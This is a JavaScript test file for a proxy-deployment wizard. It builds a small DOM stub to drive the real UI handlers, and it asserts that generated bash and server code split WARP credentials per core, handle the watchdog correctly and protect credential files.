  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

// ---- selector engine: tag, #id, .class, [attr], [attr="v"], :checked,
// comma groups, descendant combinators. Enough for every selector the
// wizard code uses.
function parseSimple(sel) {
  const out = { tag: null, id: null, classes: [], attrs: [], checked: false };
  let rest = sel.trim();
  const tagM = /^[a-zA-Z][a-zA-Z0-9-]*/.exec(rest);
  if (tagM) { out.tag = tagM[0].toLowerCase(); rest = rest.slice(tagM[0].length); }
  while (rest.length) {
    if (rest[0] === '#') { const m = /^#([a-zA-Z0-9_-]+)/.exec(rest); out.id = m[1]; rest = rest.slice(m[0].length); }
    else if (rest[0] === '.') { const m = /^\.([a-zA-Z0-9_-]+)/.exec(rest); out.classes.push(m[1]); rest = rest.slice(m[0].length); }
    else if (rest[0] === '[') {
      const m = /^\[([a-zA-Z0-9_-]+)(?:=(?:"([^"]*)"|'([^']*)'|([^\]]+)))?\]/.exec(rest);
      if (!m) throw new Error('bad attribute selector: ' + sel);
      out.attrs.push({ name: m[1], value: m[2] !== undefined ? m[2] : (m[3] !== undefined ? m[3] : (m[4] !== undefined ? m[4] : null)) });
      rest = rest.slice(m[0].length);
    } else if (rest.startsWith(':checked')) { out.checked = true; rest = rest.slice(8); }
    else throw new Error('unsupported selector part: ' + sel);
  }
  return out;
}
function matchSimple(el, s) {
  if (el.nodeType !== 1) return false;
  if (s.tag && el.tagName.toLowerCase() !== s.tag) return false;
  if (s.id && el.getAttribute('id') !== s.id) return false;
  for (const c of s.classes) if (!el.classList.contains(c)) return false;
  for (const a of s.attrs) {
    const v = el.getAttribute(a.name);
    if (v === null) return false;
    if (a.value !== null && v !== a.value) return false;
  }
  if (s.checked && !el.checked) return false;
  return true;
}
function matchSelector(el, selector) {
  const parts = selector.trim().split(/\s+/).map(parseSimple);
  // The last part must match the element itself; earlier parts match
  // ancestors (descendant combinator). Matching ancestors for the
  // last part too would make every descendant of a .card match .card.
  if (!matchSimple(el, parts[parts.length - 1])) return false;
  let cur = el.parentNode;
  for (let i = parts.length - 2; i >= 0; i--) {
    let found = false;
    while (cur) {
      if (matchSimple(cur, parts[i])) { found = true; cur = cur.parentNode; break; }
      cur = cur.parentNode;
    }
    if (!found) return false;
  }
  return true;
}

class TextNode {
  constructor(text) { this.nodeType = 3; this.text = text; this.parentNode = null; }
  get textContent() { return this.text; }
  set textContent(v) { this.text = String(v); }
}

class Element {
  constructor(tagName, doc) {
    this.nodeType = 1;
    // Real browsers report tagName in UPPERCASE for HTML elements;
    // the wizard compares el.tagName === 'INPUT', so lowercase here
    // would silently skip the live 'input' bindings.
    this.tagName = String(tagName).toUpperCase();
    this._doc = doc || null;
    this.parentNode = null;
    this.children = [];
    this._attrs = new Map();
    this._listeners = {};
    this._classSet = new Set();
    this._value = undefined;
    this._checked = false;
    this.style = {};
  }
  get id() { return this.getAttribute('id') || ''; }
  set id(v) { this.setAttribute('id', v); }
  get className() { return [...this._classSet].join(' '); }
  set className(v) {
    this._classSet = new Set(String(v || '').split(/\s+/).filter(Boolean));
    this._syncClassAttr();
  }
  _syncClassAttr() {
    const c = [...this._classSet].join(' ');
    if (c) this._attrs.set('class', c); else this._attrs.delete('class');
  }
  get classList() {
    const self = this;
    return {
      add(...names) { names.forEach((n) => self._classSet.add(n)); self._syncClassAttr(); },
      remove(...names) { names.forEach((n) => self._classSet.delete(n)); self._syncClassAttr(); },
      toggle(name, force) {
        if (force === undefined) { if (self._classSet.has(name)) self._classSet.delete(name); else self._classSet.add(name); }
        else if (force) self._classSet.add(name); else self._classSet.delete(name);
        self._syncClassAttr();
        return self._classSet.has(name);
      },
      contains(name) { return self._classSet.has(name); }
    };
  }
  get dataset() {
    const self = this;
    return new Proxy({}, {
      get(_, prop) {
        const attr = 'data-' + String(prop).replace(/[A-Z]/g, (c) => '-' + c.toLowerCase());
        return self.getAttribute(attr);
      },
      set(_, prop, v) { self.setAttribute('data-' + String(prop).replace(/[A-Z]/g, (c) => '-' + c.toLowerCase()), String(v)); return true; }
    });
  }
  getAttribute(name) { const v = this._attrs.get(String(name).toLowerCase()); return v === undefined ? null : v; }
  setAttribute(name, value) {
    name = String(name).toLowerCase();
    this._attrs.set(name, String(value));
    if (name === 'class') this._classSet = new Set(String(value).split(/\s+/).filter(Boolean));
    if (name === 'checked' && this.tagName === 'INPUT') this._checked = true;
  }
  removeAttribute(name) {
    name = String(name).toLowerCase();
    this._attrs.delete(name);
    if (name === 'class') this._classSet = new Set();
    if (name === 'checked' && this.tagName === 'INPUT') this._checked = false;
  }
  hasAttribute(name) { return this._attrs.has(String(name).toLowerCase()); }
  get value() {
    if (this._value !== undefined) return this._value;
    if (this.tagName === 'SELECT') {
      const sel = this.children.find((c) => c.nodeType === 1 && c.tagName === 'OPTION' && c.hasAttribute('selected'));
      const first = this.children.find((c) => c.nodeType === 1 && c.tagName === 'OPTION');
      const opt = sel || first;
      return opt ? (opt.getAttribute('value') ?? opt.textContent) : '';
    }
    if (this.tagName === 'INPUT' || this.tagName === 'TEXTAREA') return this.getAttribute('value') || '';
    return '';
  }
  set value(v) { this._value = String(v); }
  get checked() { return !!this._checked; }
  set checked(v) {
    v = !!v;
    if (v && this.tagName === 'INPUT' && (this.getAttribute('type') || '').toLowerCase() === 'radio') {
      // Real radio groups: checking one unchecks the rest with the
      // same name in the same document.
      const name = this.getAttribute('name');
      if (name && this._doc) {
        this._doc.querySelectorAll('input[name="' + name + '"]').forEach((other) => {
          if (other !== this) other._checked = false;
        });
      }
    }
    this._checked = v;
  }
  get type() { return this.getAttribute('type') || ''; }
  get textContent() {
    return this.children.map((c) => (c.nodeType === 3 ? c.text : c.textContent)).join('');
  }
  set textContent(v) {
    this.children = [new TextNode(String(v))];
    this.children[0].parentNode = this;
  }
  get innerHTML() {
    return this.children.map((c) => (c.nodeType === 3 ? escapeHtml(c.text) : c.outerHTML)).join('');
  }
  set innerHTML(html) {
    this.children = parseHtml(String(html), this._doc);
    this.children.forEach((c) => { c.parentNode = this; });
    if (this.tagName === 'SELECT') this._value = undefined;
  }
  get outerHTML() {
    const attrs = [...this._attrs.entries()].map(([k, v]) => ' ' + k + '="' + escapeHtml(v) + '"').join('');
    if (VOID_TAGS.has(this.tagName.toLowerCase())) return '<' + this.tagName.toLowerCase() + attrs + '>';
    return '<' + this.tagName.toLowerCase() + attrs + '>' + this.innerHTML + '</' + this.tagName.toLowerCase() + '>';
  }
  appendChild(child) {
    if (child.parentNode) child.parentNode.removeChild(child);
    child.parentNode = this;
    this.children.push(child);
    return child;
  }
  removeChild(child) {
    const i = this.children.indexOf(child);
    if (i < 0) throw new Error('removeChild: not a child');
    this.children.splice(i, 1);
    child.parentNode = null;
    return child;
  }
  insertAdjacentHTML(position, html) {
    if (position !== 'afterbegin') throw new Error('insertAdjacentHTML only supports afterbegin in this stub');
    const nodes = parseHtml(String(html), this._doc);
    nodes.forEach((n) => { n.parentNode = this; });
    this.children = [...nodes, ...this.children];
  }
  addEventListener(type, fn) { (this._listeners[type] = this._listeners[type] || []).push(fn); }
  removeEventListener(type, fn) {
    const l = this._listeners[type];
    if (l) { const i = l.indexOf(fn); if (i >= 0) l.splice(i, 1); }
  }
  dispatchEvent(event) {
    event.target = this;
    event.currentTarget = this;
    const listeners = (this._listeners[event.type] || []).slice();
    for (const fn of listeners) fn.call(this, event);
    return !event.defaultPrevented;
  }
  click() {
    if (this.tagName === 'INPUT' && (this.type === 'checkbox' || this.type === 'radio')) {
      if (this.type === 'checkbox') this.checked = !this.checked;
      else this.checked = true;
      this.dispatchEvent(makeEvent('click'));
      this.dispatchEvent(makeEvent('change'));
    } else {
      this.dispatchEvent(makeEvent('click'));
    }
  }
  select() {}
  closest(selector) {
    let cur = this;
    while (cur) {
      if (cur.nodeType === 1 && matchSelector(cur, selector)) return cur;
      cur = cur.parentNode;
    }
    return null;
  }
  querySelectorAll(selector) {
    const out = [];
    const walk = (node) => {
      for (const child of node.children || []) {
        if (child.nodeType !== 1) continue;
        for (const part of selector.split(',')) {
          if (matchSelector(child, part)) { out.push(child); break; }
        }
        walk(child);
      }
    };
    walk(this);
    return out;
  }
  querySelector(selector) {
    const all = this.querySelectorAll(selector);
    return all.length ? all[0] : null;
  }
}

function makeEvent(type) {
  return { type, target: null, currentTarget: null, defaultPrevented: false, key: undefined, preventDefault() { this.defaultPrevented = true; } };
}

// Parse an HTML fragment into element/text nodes. Handles the subset
// the wizard templates emit: nested elements, quoted attributes,
// void elements, comments, entities.
function parseHtml(html, doc) {
  const root = { children: [] };
  const stack = [root];
  let i = 0;
  const top = () => stack[stack.length - 1];
  while (i < html.length) {
    const lt = html.indexOf('<', i);
    if (lt < 0) {
      const text = decodeEntities(html.slice(i));
      if (text) top().children.push(new TextNode(text));
      break;
    }
    if (lt > i) {
      const text = decodeEntities(html.slice(i, lt));
      if (text) top().children.push(new TextNode(text));
    }
    if (html.startsWith('<!--', lt)) {
      const end = html.indexOf('-->', lt + 4);
      i = end < 0 ? html.length : end + 3;
      continue;
    }
    const gt = html.indexOf('>', lt);
    if (gt < 0) break;
    const raw = html.slice(lt + 1, gt).trim();
    i = gt + 1;
    if (!raw) continue;
    if (raw[0] === '/') {
      const name = raw.slice(1).trim().toLowerCase();
      for (let k = stack.length - 1; k > 0; k--) {
        if (stack[k].tagName.toLowerCase() === name) { stack.length = k; break; }
      }
      continue;
    }
    const selfClosing = raw.endsWith('/');
    const body = selfClosing ? raw.slice(0, -1).trim() : raw;
    const m = /^([a-zA-Z][a-zA-Z0-9-]*)/.exec(body);
    if (!m) continue;
    const tag = m[1].toLowerCase();
    const el = new Element(tag, doc);
    const attrStr = body.slice(m[0].length);
    const attrRe = /([a-zA-Z0-9_:-]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'=<>`]+)))?/g;
    let am;
    while ((am = attrRe.exec(attrStr)) !== null) {
      el.setAttribute(am[1], am[2] !== undefined ? decodeEntities(am[2]) : (am[3] !== undefined ? decodeEntities(am[3]) : (am[4] !== undefined ? decodeEntities(am[4]) : '')));
    }
    top().children.push(el);
    el.parentNode = top();
    if (!VOID_TAGS.has(tag) && !selfClosing) stack.push(el);
  }
  return root.children;
}

class Document {
  constructor() {
    this.nodeType = 9;
    this._listeners = {};
    this.documentElement = new Element('html', this);
    this.body = new Element('body', this);
    this.documentElement.parentNode = this;
    this.body.parentNode = this.documentElement;
    this.documentElement.children = [new Element('head', this), this.body];
    this.documentElement.children[0].parentNode = this.documentElement;
    this.head = this.documentElement.children[0];
  }
  createElement(tag) { return new Element(tag, this); }
  getElementById(id) {
    let found = null;
    const walk = (node) => {
      if (found) return;
      for (const child of node.children || []) {
        if (child.nodeType !== 1) continue;
        if (child.getAttribute('id') === id) { found = child; return; }
        walk(child);
        if (found) return;
      }
    };
    walk(this.documentElement);
    return found;
  }
  querySelectorAll(selector) { return this.documentElement.querySelectorAll(selector); }
  querySelector(selector) { return this.documentElement.querySelector(selector); }
  addEventListener(type, fn) { (this._listeners[type] = this._listeners[type] || []).push(fn); }
  dispatchEvent(event) {
    const listeners = (this._listeners[event.type] || []).slice();
    for (const fn of listeners) fn.call(this, event);
    return true;
  }
  execCommand() { return false; }
}

function buildWizardPage() {
  const html = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
  const body = html.slice(html.indexOf('<body'), html.indexOf('</body>'));
  const inner = body.slice(body.indexOf('>') + 1).replace(/<script[\s\S]*?<\/script>/g, '');
  const document = new Document();
  document.body.innerHTML = inner;
  const storage = new Map();
  const sandbox = {
    console, document,
    localStorage: { getItem: (k) => (storage.has(k) ? storage.get(k) : null), setItem: (k, v) => storage.set(k, String(v)), removeItem: (k) => storage.delete(k) },
    setTimeout: () => 0, clearTimeout: () => {},
    Buffer, TextEncoder, TextDecoder, crypto: globalThis.crypto
  };
  sandbox.window = sandbox;
  sandbox.window.scrollTo = () => {};
  sandbox.global = sandbox;
  vm.createContext(sandbox);
  const scripts = [
    'icons.js', 'state.js', 'utils.js', 'validator.js', 'protocols/registry.js',
    'protocols/xray/reality.js', 'protocols/xray/cdn.js', 'protocols/xray/classic.js',
    'protocols/singbox/quic.js', 'protocols/singbox/reality-tls.js', 'protocols/singbox/edge.js',
    'features/kernel.js', 'features/cert.js', 'features/warp.js', 'features/argo.js', 'features/port-hop.js',
    'generators/cmdline.js', 'generators/node-links.js', 'generators/clash.js',
    'generators/singbox-sub.js', 'generators/aggregate.js', 'generators/sub-server.js', 'generators/bash.js',
    'theme.js', 'rail.js', 'ui.js', 'wizard.js', 'app.js'
  ];
  for (const rel of scripts) vm.runInContext(fs.readFileSync(path.join(JS_DIR, rel), 'utf8'), sandbox, { filename: rel });
  document.dispatchEvent(makeEvent('DOMContentLoaded'));
  return { sandbox, document, AC: sandbox.AetherCore, UI: sandbox.UI, Wizard: sandbox.Wizard };
}

// §53 (v20.11-fix): the four live failures, exercised through the
// faithful DOM by invoking the real handlers (click / change / input
// events on elements built by the real render functions). These tests
// fail on the v20.11 code paths they replace: the old §52 coverage
// for (1)/(5a)/(5b) was source assertions and stub-DOM checks that
// never invoked a handler. (5) node-uri wrapping is a CSS property
// and is asserted on the stylesheet in §52 (5d).
const v2011fixPage = buildWizardPage();
const v2011fixDoc = v2011fixPage.document;
const v2011fixAC = v2011fixPage.AC;
const v2011fixUI = v2011fixPage.UI;
const v2011fixWizard = v2011fixPage.Wizard;
const v2011fixIp = v2011fixDoc.getElementById('f-server-ip');
v2011fixIp.value = '192.3.247.22';
v2011fixIp.dispatchEvent(makeEvent('input'));
v2011fixUI.renderProtoGrids();
assert.equal(v2011fixDoc.querySelectorAll('#proto-grid-xray .proto-card').length, 10, 'the faithful DOM must render all 10 Xray protocol cards');
assert.equal(v2011fixDoc.querySelectorAll('#proto-grid-singbox .proto-card').length, 8, 'the faithful DOM must render all 8 sing-box protocol cards');

// (3) A search with no matches shows the dedicated empty state; a
// matching search hides it again and restores the cards.
const v2011fixEmpty = v2011fixDoc.getElementById('proto-empty-state');
assert.ok(v2011fixEmpty, 'the step-2 empty-state element must exist');
assert.ok(v2011fixEmpty.classList.contains('hidden'), 'the empty state must start hidden');
const v2011fixSearch = v2011fixDoc.getElementById('proto-search');
v2011fixSearch.value = 'zzzz-no-such-proto';
v2011fixSearch.dispatchEvent(makeEvent('input'));
assert.ok(!v2011fixEmpty.classList.contains('hidden'), 'a protocol search with no matches must show the empty state');
assert.equal(v2011fixDoc.querySelectorAll('.proto-card').length, 0, 'a no-match search must hide every protocol card');
assert.equal(v2011fixDoc.getElementById('proto-grid-xray').querySelectorAll('.proto-empty').length, 0, 'the empty state must not live inside a grid (a grid re-render would wipe it)');
v2011fixSearch.value = 'hysteria';
v2011fixSearch.dispatchEvent(makeEvent('input'));
assert.ok(v2011fixEmpty.classList.contains('hidden'), 'a protocol search that matches cards must hide the empty state again');
assert.ok(v2011fixDoc.querySelectorAll('.proto-card').length > 0, 'a matching search must restore the protocol cards');
v2011fixSearch.value = '';
v2011fixSearch.dispatchEvent(makeEvent('input'));

// (4) The app matrix collapses in global (all) mode and expands back
// in selective mode, via real radio change events. It reads the
// checked radio directly, so it works even when the state is stale.
const v2011fixField = v2011fixDoc.getElementById('warp-apps-field');
const v2011fixAll = v2011fixDoc.querySelector('input[name="warp-mode"][value="all"]');
v2011fixAll.checked = true;
v2011fixAC.state.features.warp.mode = 'selective';
v2011fixUI.syncWarpAppMatrix();
assert.ok(v2011fixField.classList.contains('hidden'), 'the app matrix must collapse in global mode even when the state still says selective');
const v2011fixSel = v2011fixDoc.querySelector('input[name="warp-mode"][value="selective"]');
v2011fixSel.checked = true;
v2011fixAC.state.features.warp.mode = 'all';
v2011fixUI.syncWarpAppMatrix();
assert.ok(!v2011fixField.classList.contains('hidden'), 'the app matrix must expand in selective mode even when the state still says all');
v2011fixAll.checked = true;
v2011fixAll.dispatchEvent(makeEvent('change'));
assert.ok(v2011fixField.classList.contains('hidden'), 'switching the WARP mode radio to all must collapse the app matrix');
assert.equal(v2011fixAC.state.features.warp.mode, 'all', 'the mode change must reach the state through the Step-3 sync handler');
// Enable WARP first (as a user would), then switch mode: the sidebar
// only shows the mode label while WARP is enabled.
const v2011fixWarpEn = v2011fixDoc.getElementById('f-warp-en');
v2011fixWarpEn.checked = true;
v2011fixWarpEn.dispatchEvent(makeEvent('change'));
assert.equal(v2011fixDoc.getElementById('rail-warp').textContent, '全局 WARP', 'the sidebar must show the global WARP label after the switch');

// (1) The rand-port button refreshes the card summary in place, via a
// real click on the button built by renderConfigPanels.
v2011fixWizard.go(4);
const v2011fixNote = v2011fixDoc.getElementById('cfg-note-xr-vless-reality');
assert.ok(v2011fixNote, 'the step-4 summary must carry a stable id');
const v2011fixBefore = v2011fixNote.textContent;
assert.ok(v2011fixBefore.includes('监听端口：443'), 'the summary must start with the configured port');
const v2011fixRand = v2011fixDoc.querySelector('[data-rand-port="xr-vless-reality"]');
assert.ok(v2011fixRand, 'the rand-port button must exist on the Reality card');
v2011fixRand.click();
const v2011fixNewPort = v2011fixAC.state.protoConfig['xr-vless-reality'].port;
assert.ok(v2011fixNote.textContent.includes('监听端口：' + v2011fixNewPort), 'clicking random must refresh the card summary to the new port');
assert.ok(v2011fixNote.textContent !== v2011fixBefore, 'the summary must actually change on a random click');
assert.equal(v2011fixDoc.getElementById('pc-xr-vless-reality-port').value, String(v2011fixNewPort), 'the port input must match the state after a random click');

// (2) Changing the XHTTP TLS mode to none drops the SNI from the card
// summary via the real select change event; switching back to tls
// brings it back.
v2011fixAC.state.selectedProtocols.push('xr-xhttp-tls');
v2011fixAC.state.protoConfig['xr-xhttp-tls'] = { port: 443, security: 'auto', sni: '' };
v2011fixUI.renderConfigPanels();
const v2011fixXnote = v2011fixDoc.getElementById('cfg-note-xr-xhttp-tls');
assert.ok(v2011fixXnote.textContent.includes('SNI：'), 'the XHTTP summary must show the SNI while TLS mode is auto');
const v2011fixSec = v2011fixDoc.getElementById('pc-xr-xhttp-tls-security');
assert.ok(v2011fixSec, 'the XHTTP TLS-mode select must exist');
v2011fixSec.value = 'none';
v2011fixSec.dispatchEvent(makeEvent('change'));
assert.equal(v2011fixAC.state.protoConfig['xr-xhttp-tls'].security, 'none', 'the TLS-mode change must reach the state');
assert.ok(!v2011fixDoc.getElementById('cfg-note-xr-xhttp-tls').textContent.includes('SNI：'), 'the XHTTP summary must drop the SNI when TLS mode is none');
v2011fixSec.value = 'tls';
v2011fixSec.dispatchEvent(makeEvent('change'));
assert.ok(v2011fixDoc.getElementById('cfg-note-xr-xhttp-tls').textContent.includes('SNI：'), 'the XHTTP summary must show the SNI again when TLS mode is tls');

// §54 (v20.11-fix3): Step-5 node links break only at <wbr> — the
// v20.11-fix2 <wbr>s after / & ? = were not enough live: with
// overflow-wrap: anywhere the browser still filled the line by
// cutting a token mid-word instead of breaking early at the <wbr>
// before it (the XHTTP link split "%2Fxhttp" into "%2Fx"|"http").
// The renderer now also splits any segment longer than 16 chars
// into 16-char chunks with <wbr> between them, and .node-uri uses
// overflow-wrap: normal, so breaks can only land on a <wbr> (or a
// hyphen/space) — never mid-token. The displayed text (and the
// copied link) stay byte-identical to the generated link.
const v2011fix2Page = buildWizardPage();
const v2011fix2Doc = v2011fix2Page.document;
const v2011fix2AC = v2011fix2Page.AC;
const v2011fix2Wizard = v2011fix2Page.Wizard;
const v2011fix2Ip = v2011fix2Doc.getElementById('f-server-ip');
v2011fix2Ip.value = '192.3.247.22';
v2011fix2Ip.dispatchEvent(makeEvent('input'));
v2011fix2Wizard.go(5);
const v2011fix2Links = v2011fix2AC.generators.nodeLinks.generate(v2011fix2AC.state);
const v2011fix2Uris = v2011fix2Doc.querySelectorAll('.node-uri');
assert.equal(v2011fix2Uris.length, v2011fix2Links.length, 'step 5 must render one .node-uri per generated node link');
assert.ok(v2011fix2Links.length >= 2, 'the default state must generate at least two node links');
v2011fix2Links.forEach(function(item, idx) {
  const uriEl = v2011fix2Uris[idx];
  // The displayed text must be the link itself: <wbr> carries no
  // characters, so nothing is added or lost.
  assert.equal(uriEl.textContent, item.link, 'the displayed node link must read exactly as the generated link');
  // <wbr> count: one after each delimiter, plus one between each
  // pair of 16-char chunks inside a segment longer than 16 chars.
  const parts54 = item.link.split(/([/&?=])/);
  let expectedWbrs54 = 0;
  parts54.forEach(function(p) {
    if (/^[/&?=]$/.test(p)) expectedWbrs54 += 1;
    else expectedWbrs54 += Math.max(0, Math.ceil(p.length / 16) - 1);
  });
  const wbrs = uriEl.querySelectorAll('wbr');
  assert.equal(wbrs.length, expectedWbrs54, 'one <wbr> must follow each / & ? = plus one between each pair of 16-char chunks');
  const kids = uriEl.children;
  for (let i = 0; i < kids.length; i++) {
    if (kids[i].tagName === 'WBR') {
      const prev = kids[i - 1];
      assert.ok(prev && prev.nodeType === 3 && (/[/&?=]$/.test(prev.text) || prev.text.length === 16), 'every <wbr> must sit directly after a / & ? = or a full 16-char chunk');
    }
  }
  // No unbroken text run may exceed 16 chars: with a <wbr> after
  // every delimiter and inside every long segment, the browser never
  // needs a mid-token break and nothing can overflow a narrow
  // container.
  kids.forEach(function(c) {
    if (c.nodeType === 3) assert.ok(c.text.length <= 16, 'no unbroken text run may exceed 16 chars, got ' + c.text.length + ': ' + c.text);
  });
  // The tokens the live browser split must survive whole: pbk and
  // %2Fxhttp must each sit inside a single text run, not straddle a
  // <wbr>.
  assert.ok(!/pbk/.test(item.link) || uriEl.children.some((c) => c.nodeType === 3 && c.text.includes('pbk=')), 'the pbk token must not be split by a <wbr>');
  assert.ok(!/%2Fxhttp/.test(item.link) || uriEl.children.some((c) => c.nodeType === 3 && c.text.includes('%2Fxhttp')), 'the %2Fxhttp token must not be split by a <wbr>');
});
// The copy button must still hand over the exact generated link.
// Compare element-wise with ==: deepEqual would fail on the
// cross-realm arrays (the generated links live in the vm realm, the
// captured copies in this one) even when every string is identical.
const v2011fix2Copied = [];
v2011fix2AC.copyText = function(text) { v2011fix2Copied.push(text); };
v2011fix2Doc.querySelectorAll('.node-row button').forEach(function(btn) { btn.click(); });
assert.equal(v2011fix2Copied.length, v2011fix2Links.length, 'copying must yield one link per node link');
v2011fix2Copied.forEach(function(text, idx) {
  assert.equal(text, v2011fix2Links[idx].link, 'copying node link ' + idx + ' must yield the exact generated link');
});

// §55 (v20.12): Gemini WARP fix plan — three stacked defects from the
// 2026-12-12 VPS test. (A) `aether warp off` only stopped the watchdog,
// so a reboot revived it to restart cores whose WARP was off, and
// `aether status` only read warp.json / probed one port. (B) Hot-switch
// left sing-box 40000 dead ~18 min: both cores shared one WireGuard
// private key (same public key handshaking the same PoP in the same
// second), and the readiness check only warned instead of healing.
// (C) Self-signed deploys deleted fullchain.pem, so switching back to a
// domain forced a fresh Let's Encrypt issuance into the 5/168h limit.
// The plan's watchdog cooldown stays 600s (v20.10) — the plan's 300s
// was not adopted.
const v212WarpState = AC.defaultState();
v212WarpState.serverIp = '203.0.113.10';
v212WarpState.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v212WarpState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' }
};
v212WarpState.features.warp.enabled = true;
v212WarpState.features.warp.mode = 'selective';
v212WarpState.features.warp.apps = ['openai'];
v212WarpState.features.warp.watchdog = true;
v212WarpState.features.cert.type = 'selfsign';
AC.state = v212WarpState;
const v212WarpSh = AC.generators.bash.generate(AC.state);
// (B) split credentials: one independent registration per core.
assert.ok(v212WarpSh.includes('register_one_warp() {'), 'the deploy script must define the per-core WARP registrar');
assert.ok(v212WarpSh.includes('register_one_warp "${AC_DIR}/warp_sb.json" "Sing-box"'), 'the deploy script must register a sing-box-only WARP credential');
assert.ok(v212WarpSh.includes('register_one_warp "${AC_DIR}/warp_xr.json" "Xray"'), 'the deploy script must register an Xray-only WARP credential');
assert.ok(v212WarpSh.includes('cp -f "${AC_DIR}/warp_sb.json" "${AC_DIR}/warp.json"'), 'a warp.json compat copy must be kept from the sing-box credential');
assert.ok(v212WarpSh.includes('chmod 600 "${AC_DIR}/warp"*.json'), 'all WARP credential files must be chmod 600');
assert.ok(v212WarpSh.includes('WARP_OUT="$out_file"'), 'each registration must write to its own credential file');
assert.ok(v212WarpSh.includes('warp_file = "/etc/aethercore/warp_xr.json"'), 'xray.json generation must prefer warp_xr.json');
assert.ok(v212WarpSh.includes('warp_file = "/etc/aethercore/warp_sb.json"'), 'sing-box.json generation must prefer warp_sb.json');
assert.ok(v212WarpSh.includes('if os.path.exists(warp_file):'), 'each core must fall back to warp.json when its split file is missing');
assert.ok(v212WarpSh.includes('chmod 600 "${AC_DIR}/state.json" "${AC_DIR}/raw_cfg.json" "${AC_DIR}/warp.json" "${AC_DIR}/warp_sb.json" "${AC_DIR}/warp_xr.json"'), 'the deploy tail must chmod the split credential files');
// Single-core deploys must not register the absent core's credential.
const v212SbOnly = AC.defaultState();
v212SbOnly.serverIp = '203.0.113.10';
v212SbOnly.selectedProtocols = ['sb-vless-reality'];
v212SbOnly.protoConfig = { 'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
v212SbOnly.features.warp.enabled = true;
v212SbOnly.features.warp.mode = 'selective';
v212SbOnly.features.warp.apps = ['openai'];
v212SbOnly.features.cert.type = 'selfsign';
AC.state = v212SbOnly;
const v212SbOnlySh = AC.generators.bash.generate(AC.state);
assert.ok(v212SbOnlySh.includes('register_one_warp "${AC_DIR}/warp_sb.json" "Sing-box"'), 'a sing-box-only deploy must still register its own credential');
assert.ok(v212SbOnlySh.includes('rm -f "${AC_DIR}/warp_xr.json"'), 'a sing-box-only deploy must remove any stale Xray credential');
// (A) watchdog reads state.json and skips probing while WARP is off.
assert.ok(v212WarpSh.includes('is_warp_enabled() {'), 'the watchdog must define the state.json enabled check');
assert.ok(v212WarpSh.includes("get('warp',{}).get('enabled', False)"), 'the watchdog must read warp.enabled from state.json');
assert.ok(v212WarpSh.includes('if [ "$(is_warp_enabled)" != "1" ]; then FAIL_SB=0; FAIL_XR=0; continue; fi'), 'the watchdog must sleep without probing while WARP is off');
assert.ok(v212WarpSh.includes('[ -f /etc/aethercore/warp_sb.json ] || [ -f /etc/aethercore/warp.json ]'), 'the watchdog must probe sing-box only when its own credential file exists');
assert.ok(v212WarpSh.includes('[ -f /etc/aethercore/warp_xr.json ] || [ -f /etc/aethercore/warp.json ]'), 'the watchdog must probe Xray only when its own credential file exists');
assert.ok(v212WarpSh.includes('$((NOW - LAST_SB)) -ge 600'), 'the watchdog cooldown stays 10 minutes (the plan proposed 300s; not adopted)');
assert.ok(!v212WarpSh.includes('-ge 300'), 'no 300-second watchdog cooldown may appear');
// WARP-off deploys must clean all three credential files.
const v212NoWarp = AC.defaultState();
v212NoWarp.serverIp = '203.0.113.10';
v212NoWarp.selectedProtocols = ['xr-vless-reality'];
v212NoWarp.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
v212NoWarp.features.warp.enabled = false;
v212NoWarp.features.cert.type = 'selfsign';
AC.state = v212NoWarp;
const v212NoWarpSh = AC.generators.bash.generate(AC.state);
assert.ok(v212NoWarpSh.includes('"${AC_DIR}/warp_sb.json" "${AC_DIR}/warp_xr.json"'), 'a WARP-off deploy must remove the split credential files too');
lintBashScript(v212WarpSh, 'v212-warp-split');
lintBashScript(v212SbOnlySh, 'v212-warp-sb-only');
// (A/B) server side: off disables, on re-enables, restarts stagger,
// readiness heals (restart -> re-register -> warn, never fail).
assert.ok(v209CfgSrc.includes('def _refresh_core_warp_credential(cred_path: str)'), 'the server must define the per-core credential re-registration fallback');
assert.ok(v209CfgSrc.includes('def _inject_warp_cred(cfg: dict, is_xray: bool, cred: dict):'), 'the server must define the per-core credential injector');
assert.ok(v209CfgSrc.includes('has_any_warp = any('), 'the hot switch must accept any of warp.json / warp_sb.json / warp_xr.json');
assert.ok(v209CfgSrc.includes('systemctl", "disable", "--now", "ac-warp-watchdog'), 'warp off must disable (not just stop) the watchdog');
assert.ok(v209CfgSrc.includes('systemctl", "enable", "--now", "ac-warp-watchdog'), 'switching WARP back on must re-enable the watchdog');
assert.ok(v209CfgSrc.includes('time.sleep(2)  # stagger restarts'), 'core restarts in a hot switch must be staggered by 2 seconds');
assert.ok(v209CfgSrc.includes('首轮未通，正在重启'), 'a failed first probe round must restart the core and retry');
assert.ok(v209CfgSrc.includes('申请独立新凭据兜底'), 'a still-failing core must get a freshly registered independent credential');
assert.ok(v209CfgSrc.includes('独立新凭据切换并探测恢复成功'), 'a successful credential fallback must be reported');
assert.ok(v209CfgSrc.includes('[WARN] WARP 探针 {port} 暂未就绪，Watchdog 将继续后台守护恢复'), 'the hot switch must only warn (never fail) when all self-heal rounds fail');
assert.ok(!v209CfgSrc.includes('"stop", "ac-warp-watchdog"'), 'no bare stop of the watchdog may remain in the hot-switch path');
// (A) CLI status reads state.json and probes both ports.
const v212CliSrc = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
assert.ok(v212CliSrc.includes("get('warp',{})"), 'aether status must read the WARP switch from state.json');
assert.ok(v212CliSrc.includes('已关闭 (off)'), 'aether status must say the WARP exit is off when warp is disabled');
assert.ok(v212CliSrc.includes('WARP (Sing-box)'), 'aether status must show the sing-box WARP probe separately');
